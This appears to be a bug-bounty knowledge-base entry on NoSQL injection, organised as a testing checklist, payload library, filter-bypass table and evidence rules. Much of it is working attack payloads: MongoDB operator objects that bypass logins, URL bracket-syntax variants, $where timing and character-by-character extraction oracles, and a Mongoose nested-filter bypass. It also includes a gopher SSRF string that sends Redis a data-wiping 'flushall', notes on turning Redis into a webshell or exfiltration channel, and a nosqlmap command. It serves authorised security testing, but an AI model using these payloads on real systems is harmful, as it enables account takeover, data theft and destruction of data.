# NoSQL Injection — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus (hunt-nosqli, argus) + writeups corpus. Reference
> material only — NOT a confirmed finding. Promote any specific instance through the normal
> Exploitability Gate (AGENTS.md §10) before reporting.

## Attacker Model

NoSQL injection is most valuable when it bypasses authentication (Critical, usually logs you in
as the first/admin document in the collection) or dumps the whole user collection (High). It
exists wherever a JSON body or query-string param is forwarded into a MongoDB/CouchDB/Elasticsearch
/Redis query without validating that the value is a plain string, not an operator object.

## Testing Checklist

1. Fingerprint the stack: MongoDB error strings, `mongoose`/`monk` in JS bundles, `X-Powered-By:
   Express` (Node+Mongo is the common pairing), CouchDB `/_utils` (Futon/Fauxton), Redis reachable
   via SSRF (port 6379), Elasticsearch `:9200` reachable.
2. On every JSON login/search/filter body, swap a scalar value for an operator object and watch
   for a 401→200 flip or a body-length jump >25%.
3. Test URL-param array/bracket syntax (`username[$gt]=&password[$gt]=`) — this is how the
   operator-injection survives even when the backend does `JSON.parse` only on the body, not the
   query string.
4. If operator injection is rejected, fuzz for a *string-context* `$where` build instead (the app
   concatenates input into a JS string rather than accepting an operator object) — send `' " \` {
   ; $` and look for any 500/behavior change, then break out with `' || '1'=='1`.
5. Confirm `$where` is actually enabled (many MongoDB deployments disable it) via a time-based
   probe before building a full char-by-char oracle on top of it.
6. Chain to Redis/Elasticsearch if SSRF is available — don't treat NoSQLi and SSRF as unrelated;
   an internal Redis on 6379 or old Elasticsearch on 9200 reachable through a confirmed SSRF is a
   direct escalation path.

## Technique / Payload Library

**MongoDB auth bypass (JSON body):**
```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"username": "admin", "password": {"$ne": "wrong"}}
{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": "x"}}
```

**URL-param / form bracket syntax (Express `qs` / PHP-style arrays):**
```
username[$gt]=&password[$gt]=
q[$regex]=.*&q[$options]=i
username[$ne]=invalid&password[$ne]=invalid
```

**`$where` time-based blind (confirm it's enabled first):**
```json
{"q": {"$where": "function(){var d=new Date();while(new Date()-d<5000){}; return true;}"}}
```
5+ second delay = confirmed. Then build a boolean char-by-char oracle:
```json
{"q": {"$where": "function(){if(this.username.match(/^a/)){sleep(3000);} return true;}"}}
```

**String-context `$where` breakout** (app builds `"this.name=='"+input+"'"` rather than accepting
an operator object — fuzz `' " \` { ; $` first, then):
```
' || '1'=='1
' && this.password.match(/^a/) || 'x'=='y
```

**Mongoose ORM nested-filter bypass (modern, CVE-2024-53900 / CVE-2025-23061 class):** a `match`
object forwarded into `populate({path:'author', match:{...}})` can still reach raw `$where` even
when the top-level query looks sanitized:
```js
Model.find().populate({path:'author', match:{$where:"sleep(5000) || true"}})
```
Test any `populate`/`include`/`expand`-style nested-filter param the same way.

**Redis via SSRF (gopher):**
```
/fetch?url=gopher://127.0.0.1:6379/_*1%0d%0a%248%0d%0aflushall%0d%0a
```
Then `CONFIG SET`/`SLAVEOF` for a webshell or OOB exfil if Redis has write access to web root.

**Bypass table:**
| Defense | Bypass |
|---|---|
| JSON.parse rejects objects | Switch to array/bracket form: `password[$ne]=x` in URL params |
| Sanitizes literal `$` | Unicode-escape the key: `{"$\u0067t": ""}` / `{"user\u006eame": {"$gt": ""}}` |
| Blocks top-level operator keys | Nest the operator deeper in the object structure (e.g. inside `populate.match`) |

**Automation:** `nosqlmap -u "https://$TARGET/api/login" --attack 1` (auth bypass), `--attack 2`
(data extraction).

## Known False-Positive Patterns

- A length/status change that doesn't reproduce 3x is noise — WAF jitter and timestamp/CSRF-token
  padding in the response body look identical to a successful operator injection on a single trial.
- `$where` "delay" under ~3.5s is not a reliable timing confirmation — re-run with a heavier sleep
  and compare against a true baseline, not a single sample.
- A 401→200 flip without a *usable session* (no valid cookie/token issued) is not an auth bypass —
  confirm you can reach an authenticated-only resource with the resulting session.

## Evidence Requirements

- Baseline (wrong-credential, scalar value) request/response pair vs the operator-injected pair.
- For auth bypass: the resulting session actually reaching an authenticated resource.
- For `$where` timing: 3+ trials at baseline vs 3+ trials at delay, non-overlapping.
- For Redis/Elasticsearch chains: the SSRF proof plus the internal-service response it unlocked.

## Related Writeups

- `writeups/processed/miscellaneous-nosql-injection.md`
- `writeups/processed/miscellaneous-study-this-if-you-like-to-learn-mongo-sql-injection.md`
- Rocket.Chat pre-auth blind NoSQLi via `getPasswordPolicy` (CVE-2021-22911, H1 #1130721) — Mongo
  `$regex` operator brute-forced a password-reset token char-by-char via a timing/boolean
  side-channel, chained to admin password reset → RCE via integrations. See also `memory/targets/sqli.md`
  (shares the hunt-sqli skill's modern-CVE backfill) and `memory/targets/idor.md`.

## Sources

- `D:\Dev\HUNTING\skills2\skills2\hunt-nosqli\SKILL.md`
- `D:\Dev\HUNTING\skills2\skills2\argus\SKILL.md` (§3 NoSQL injection scanner)
- `D:\Dev\HUNTING\skills2\skills2\hunt-sqli\SKILL.md` (NoSQL/ORM-bypass CVE backfill section)
